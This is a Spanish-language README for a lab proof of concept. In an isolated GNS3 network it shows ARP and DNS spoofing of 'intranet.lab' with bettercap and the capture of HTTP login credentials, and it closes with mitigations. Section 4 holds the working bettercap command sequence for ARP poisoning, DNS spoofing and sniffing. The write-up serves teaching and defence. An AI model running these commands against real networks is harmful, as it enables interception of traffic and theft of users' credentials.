# poc-mitm-dns-spoofing
PoC de ataque Man-in-the-Middle (ARP + DNS Spoofing) y captura de credenciales HTTP en GNS3.
# PoC: Ataque Man-in-the-Middle (ARP + DNS Spoofing) y Captura de Credenciales HTTP

Prueba de concepto (PoC) desarrollada en un entorno virtualizado en **GNS3** para demostrar cómo un atacante situado en la misma red local puede interceptar tráfico legítimo, suplantar la resolución de un dominio interno (`intranet.lab`) y capturar credenciales transmitidas en texto plano mediante **HTTP**.

---

## 1. Información sobre la vulnerabilidad

### ¿En qué consiste y qué hace?
El ataque encadena tres debilidades clásicas de red que permiten ejecutar un **Man-in-the-Middle (MitM)** completo sobre una red de área local (LAN):

1. **Envenenamiento de caché ARP (*ARP Spoofing*):** El protocolo ARP carece de mecanismos de autenticación para verificar la identidad de quien responde a una petición. Un atacante envía paquetes ARP falsificados asociando su propia dirección MAC con las direcciones IP de la víctima y del servidor, logrando que todo el tráfico entre ambos pase por su interfaz de red.
2. **Suplantación de DNS (*DNS Spoofing*):** Las consultas DNS tradicionales viajan sin cifrar ni firmar sobre UDP/53. Una vez posicionado en medio de la comunicación, el atacante intercepta la petición DNS de la víctima hacia `intranet.lab` y responde antes que el servidor legítimo, entregando la dirección IP del atacante en lugar de la real.
3. **Transmisión en texto claro sobre HTTP:** Al carecer de cifrado TLS (HTTPS), cualquier formulario enviado mediante peticiones `HTTP POST` expone directamente en el cuerpo del paquete el usuario y la contraseña introducidos por la víctima, permitiendo su lectura inmediata con un analizador de tráfico.

### Protocolos vulnerados
* **ARP (Capa 2):** Falsificación de tablas ARP (`IP ↔ MAC`) para desviar el flujo de tramas Ethernet hacia el equipo atacante.
* **DNS (Capa 7 - UDP/53):** Inyección de respuestas DNS falsas (`Registro A`) redirigiendo `intranet.lab` hacia el servidor web controlado por el atacante.
* **HTTP (Capa 7 - TCP/80):** Interceptación y lectura en texto plano (`application/x-www-form-urlencoded`) de las credenciales enviadas en el formulario de inicio de sesión.

---

## 2. Arquitectura del laboratorio y herramientas empleadas

### Topología de red (`192.168.50.0/24`)

| Nodo | Sistema Operativo | Dirección IP | Rol en la PoC | Servicios |
| :--- | :--- | :--- | :--- | :--- |
| **Servidor** | Alpine Linux | `192.168.50.10` | Servidor web y DNS legítimo | `apache2`, `dnsmasq` (`intranet.lab`) |
| **Atacante** | Kali Linux | `192.168.50.20` | Equipo MitM y portal suplantado | `bettercap`, `apache2`, `wireshark`, `ethtool` |
| **Víctima** | Lubuntu | `192.168.50.30` | Usuario final | Navegador web (Firefox) |

### Herramientas utilizadas
* **GNS3 y VirtualBox:** Simulación de la topología de red aislada y ejecución de las máquinas virtuales/contenedores.
* **Bettercap (`v2.41.5`):** Ejecución del reconocimiento activo (`net.probe`), envenenamiento ARP bidireccional (`arp.spoof`), suplantación DNS (`dns.spoof`) y captura de paquetes (`net.sniff`).
* **Apache2 y Dnsmasq:** Despliegue del portal legítimo y resolución DNS en Alpine, y alojamiento de la página web falsa en Kali.
* **Wireshark:** Inspección detallada de paquetes para verificar la respuesta DNS falsa y el flujo `HTTP POST` en texto plano.
* **ethtool:** Desactivación del *checksum offloading* en la interfaz virtual de Kali para evitar el descarte de paquetes reenviados.

---

## 3. Vídeo de la Prueba de Concepto (PoC)

> **[Enlace al vídeo de la PoC (máx. 10 min)](#)** *(Sustituir `#` por el enlace a YouTube en oculto, Google Drive o el archivo subido al repositorio)*

**Contenido demostrado en el vídeo:**
1. Acceso legítimo inicial desde Lubuntu a `http://intranet.lab` resolviendo contra Alpine (`192.168.50.10`).
2. Configuración y lanzamiento del ataque MitM (`arp.spoof` + `dns.spoof`) desde Kali (`192.168.50.20`).
3. Redirección transparente de la víctima al portal falso y captura de credenciales en texto claro tanto en **Bettercap** como en **Wireshark**.
4. Explicación de los protocolos afectados y medidas de mitigación aplicables.

---

## 4. Pasos importantes de la PoC

### Fase 1: Verificación del entorno legítimo
1. Comprobar en **Alpine (`192.168.50.10`)** que el servidor web y el servicio DNS responden correctamente:
   ```sh
   wget -qO- [http://192.168.50.10](http://192.168.50.10) && nslookup intranet.lab 192.168.50.10
   ```
2. Desde **Lubuntu (`192.168.50.30`)**, acceder en Firefox a `http://intranet.lab` e iniciar sesión para confirmar el funcionamiento normal antes del ataque.

### Fase 2: Preparación del atacante y ejecución en Bettercap
1. En **Kali (`192.168.50.20`)**, desactivar el *offloading* de red, verificar conectividad con ambos nodos y levantar el servidor web falso:
   ```bash
   sudo ethtool -K eth0 rx off tx off gro off gso off
   ping -c 1 192.168.50.10 && ping -c 1 192.168.50.30
   sudo systemctl enable --now apache2
   ```
2. Iniciar `bettercap -iface "eth0"` y ejecutar los módulos de ataque:
   ```text
   net.probe on
   set arp.spoof.fullduplex true
   set arp.spoof.targets 192.168.50.10,192.168.50.30
   arp.spoof on
   set dns.spoof.all true
   set dns.spoof.domains intranet.lab,*.intranet.lab
   set dns.spoof.address 192.168.50.20
   dns.spoof on
   set net.sniff.local true
   set net.sniff.verbose true
   set net.sniff.filter tcp port 80
   net.sniff on
   ```

### Fase 3: Redirección de la víctima y captura de credenciales
1. En **Lubuntu (`192.168.50.30`)**, vaciar la caché DNS local para forzar una nueva consulta y abrir una ventana privada en Firefox:
   ```bash
   sudo resolvectl flush-caches
   ```
2. Acceder de nuevo a `http://intranet.lab` e introducir las credenciales en el formulario:
   * El navegador carga la página suplantada alojada en Kali (`192.168.50.20`).
   * **Bettercap** imprime en consola la petición `HTTP POST` con el usuario y la contraseña en texto claro.
   * En **Wireshark** (filtrando por `dns.qry.name == "intranet.lab" || http.request.method == "POST"`), se confirma la respuesta DNS manipulada (`A 192.168.50.20`) y el envío del formulario sin cifrar (*Follow → HTTP Stream*).

---

## 5. Medidas de mitigación

Para proteger una infraestructura real frente a este vector de ataque se deben aplicar controles en varias capas:

1. **Cifrado del tráfico web mediante HTTPS (TLS 1.3) y HSTS:**
   * Sustituir HTTP por **HTTPS** cifra el contenido de las peticiones `POST`, impidiendo que un atacante en posición MitM pueda leer credenciales aunque intercepte los paquetes.
   * Habilitar **HSTS (*HTTP Strict Transport Security*)** obliga al navegador a conectarse exclusivamente por HTTPS y bloquea ataques de degradación (*SSL Stripping*).
2. **Protección contra ARP Spoofing en switches gestionables:**
   * Activar **DHCP Snooping** para construir una base de datos fiable de asignaciones `IP ↔ MAC ↔ Puerto`.
   * Habilitar **Dynamic ARP Inspection (DAI)** para descartar automáticamente paquetes ARP cuyas direcciones no coincidan con la tabla de confianza, complementado con **Port Security** para limitar las direcciones MAC permitidas por puerto.
3. **Autenticación y cifrado de consultas DNS:**
   * Implementar **DNSSEC** en los servidores DNS autoritativos para firmar criptográficamente los registros y detectar respuestas manipuladas.
   * Utilizar **DoH (*DNS over HTTPS*)** o **DoT (*DNS over TLS*)** para cifrar las consultas DNS entre clientes y resolutores.
4. **Segmentación de red y monitorización:**
   * Aislar servidores internos y equipos de usuario en **VLANs** separadas controladas por reglas de firewall/ACL.
   * Desplegar sistemas IDS/IPS o herramientas de monitorización (como *Arpwatch*) para alertar ante cambios inesperados de direcciones MAC en la red.
